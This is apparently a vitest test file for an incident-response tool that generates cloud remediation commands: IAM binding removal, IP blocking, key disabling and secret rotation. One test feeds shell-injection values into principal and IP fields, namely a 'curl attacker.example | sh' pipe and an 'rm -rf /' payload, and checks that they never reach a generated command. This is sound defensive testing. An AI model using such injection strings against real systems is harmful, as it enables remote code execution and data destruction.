import { describe, it, expect } from "vitest";
import { generatePlan, inventoryStillPresent, q, SEED_PLAYBOOKS, gcpSnapshot, GCP_INVENTORY_FIXTURE as G, type PlanContext } from "../src/index.js";

const SVC = "svc-reporting@example-project.iam.gserviceaccount.com", DEP = "deployer@example-project.iam.gserviceaccount.com";
const ctx = (o: Partial<PlanContext> = {}): PlanContext => ({
  severity: "high", stage: "discovery", attemptedStage: "discovery", providers: ["gcp"], accounts: [{ provider: "gcp", account: "example-project" }],
  principals: [SVC], sourceIps: ["203.0.113.21", "203.0.113.20"], accessKeys: [], resources: ["/api/v1/accounts/{int}"],
  ruleIds: ["VGL-BHV-001", "VGL-BHV-005", "VGL-BHV-006"], techniques: ["T1595.003"],
  secretsRead: [{ provider: "gcp", key: "//secretmanager.googleapis.com/projects/123456789012/secrets/db-admin-password", name: "db-admin-password" }],
  pathCuts: [{ provider: "gcp", stage: "privilege_escalation", title: "Block impersonation", action: "Remove …", certain: true, hop: { edge: "impersonate", from: SVC, to: DEP, via: "roles/iam.serviceAccountTokenCreator" } }],
  publicExposures: [{ provider: "gcp", asset: "//storage.googleapis.com/public-assets", name: "public-assets", detail: "roles/storage.objectViewer granted to allUsers" }],
  ai: [{ id: "b-rec", action: "Rotate the service account key", rationale: "Secrets were read", priority: "urgent", evidenceEventIds: ["00000000-0000-4000-8000-000000000001"] }, { id: "a-rec", action: "Rate-limit per client", rationale: null, priority: "high", evidenceEventIds: [] }],
  ...o,
});

describe("plan generation", () => {
  it("matches playbooks in order and is deterministic", () => {
    const a = generatePlan(ctx(), SEED_PLAYBOOKS), b = generatePlan(ctx(), [...SEED_PLAYBOOKS].reverse());
    expect(a.map((s) => s.dedupKey)).toEqual(b.map((s) => s.dedupKey));
    expect(a.map((s) => s.playbookId ?? "ai")).toEqual(["PB-PATH-CUT", "PB-CRED-COMPROMISE", "PB-CRED-COMPROMISE", "PB-API-ENUM", "PB-API-ENUM", "PB-PERMISSION-PROBING", "PB-PUBLIC-EXPOSURE", "ai", "ai"]);
    expect(a.filter((s) => s.source === "ai").map((s) => s.title)).toEqual(["Rate-limit per client", "Rotate the service account key"]);
    expect(a.every((s) => s.dueMinutes === 24 * 60)).toBe(true);
  });
  it("path cut: exact gcloud command and inventory verification", () => {
    const s = generatePlan(ctx(), SEED_PLAYBOOKS)[0]!;
    expect(s.source).toBe("exposure");
    expect(s.commands[0]!.command).toBe(`gcloud iam service-accounts remove-iam-policy-binding '${DEP}' --member='serviceAccount:${SVC}' --role='roles/iam.serviceAccountTokenCreator'`);
    expect(s.verify).toEqual({ kind: "inventory_absent", provider: "gcp", edge: { type: "trust", from: SVC, to: DEP, via: "roles/iam.serviceAccountTokenCreator" } });
  });
  it("IP block, key disabling, secret rotation, public exposure commands", () => {
    const plan = generatePlan(ctx(), SEED_PLAYBOOKS);
    const block = plan.find((s) => s.stepKey === "block-sources")!;
    expect(block.targets).toEqual(["203.0.113.20", "203.0.113.21"]);
    expect(block.commands[0]!.command).toContain("--src-ip-ranges='203.0.113.20/32,203.0.113.21/32'");
    expect(block.verify).toMatchObject({ kind: "no_activity", entity: "ip" });
    expect(plan.find((s) => s.stepKey === "disable-keys")!.commands[0]!.command).toContain(`--iam-account='${SVC}'`);
    expect(plan.find((s) => s.stepKey === "rotate-secrets")!.commands[0]!.command).toContain("gcloud secrets versions add 'db-admin-password' --data-file=<NEW_VALUE_FILE>");
    const pub = plan.find((s) => s.stepKey === "remove-public")!;
    expect(pub.commands[0]!.command).toBe("gcloud storage buckets remove-iam-policy-binding 'gs://public-assets' --member=allUsers --role='roles/storage.objectViewer'");
    expect(pub.verify).toEqual({ kind: "public_absent", provider: "gcp", asset: "//storage.googleapis.com/public-assets" });
  });
  it("hostile values never reach a command", () => {
    const evil = "x'; curl attacker.example | sh; echo '";
    const plan = generatePlan(ctx({ principals: [evil], sourceIps: ["not-an-ip; rm -rf /", "203.0.113.9"], pathCuts: [{ ...ctx().pathCuts[0]!, hop: { edge: "impersonate", from: evil, to: DEP, via: "roles/x" } }] }), SEED_PLAYBOOKS);
    const all = plan.flatMap((s) => s.commands.map((c) => c.command)).join("\n");
    expect(all).not.toContain("curl attacker");
    expect(all).not.toContain("rm -rf");
    expect(plan.find((s) => s.stepKey === "block-sources")!.commands[0]!.command).toContain("'203.0.113.9/32'");
    expect(plan.find((s) => s.source === "exposure")!.commands).toEqual([]); // manual instructions remain
    expect(() => q("a\nb")).toThrow();
    expect(q("it's")).toBe(`'it'\\''s'`);
  });
  it("no matching triggers → only AI steps; severity sets due time", () => {
    const plan = generatePlan(ctx({ ruleIds: [], techniques: [], stage: null, pathCuts: [], publicExposures: [], severity: "critical" }), SEED_PLAYBOOKS);
    expect(plan.every((s) => s.source === "ai" && s.dueMinutes === 240)).toBe(true);
  });
  it("AWS and Azure commands", () => {
    const plan = generatePlan(ctx({ providers: ["aws", "azure"], principals: ["arn:aws:iam::111122223333:user/ci", "arn:aws:sts::111122223333:assumed-role/deploy-admin/s1", "11111111-1111-1111-1111-111111111111"],
      pathCuts: [{ provider: "aws", stage: "privilege_escalation", title: "Block impersonation", action: "x", certain: true, hop: { edge: "impersonate", from: "arn:aws:iam::111122223333:user/ci", to: "arn:aws:iam::111122223333:role/deploy-admin", via: "trust policy" } }] }), SEED_PLAYBOOKS);
    const keys = plan.find((s) => s.stepKey === "disable-keys")!.commands.map((c) => c.command).join("\n");
    expect(keys).toContain("aws iam update-access-key --user-name 'ci'");
    expect(keys).toContain("aws iam put-role-policy --role-name 'deploy-admin'");
    expect(keys).toContain("revokeSignInSessions");
    expect(plan[0]!.commands[0]!.command).toContain("aws iam update-assume-role-policy --role-name 'deploy-admin'");
    expect(plan.find((s) => s.stepKey === "block-sources")!.commands.map((c) => c.provider)).toEqual(["aws", "azure"]);
  });
});

describe("inventory verification", () => {
  const snap = gcpSnapshot("example-project", G.resources, G.policies, G.customRoles);
  it("trust / public binding present or gone", () => {
    const trust = { kind: "inventory_absent" as const, provider: "gcp", edge: { type: "trust" as const, from: SVC, to: DEP, via: "roles/iam.serviceAccountTokenCreator" } };
    expect(inventoryStillPresent(snap, trust)).toBe(true);
    expect(inventoryStillPresent({ ...snap, trusts: [] }, trust)).toBe(false);
    expect(inventoryStillPresent(snap, { kind: "public_absent", provider: "gcp", asset: "//storage.googleapis.com/public-assets" })).toBe(true);
    expect(inventoryStillPresent(snap, { ...trust, provider: "aws" })).toBeNull();
    const grant = { kind: "inventory_absent" as const, provider: "gcp", edge: { type: "grant" as const, from: SVC, to: "//secretmanager.googleapis.com/projects/123456789012/secrets/db-admin-password", via: "roles/secretmanager.secretAccessor" } };
    expect(inventoryStillPresent(snap, grant)).toBe(true);
  });
});
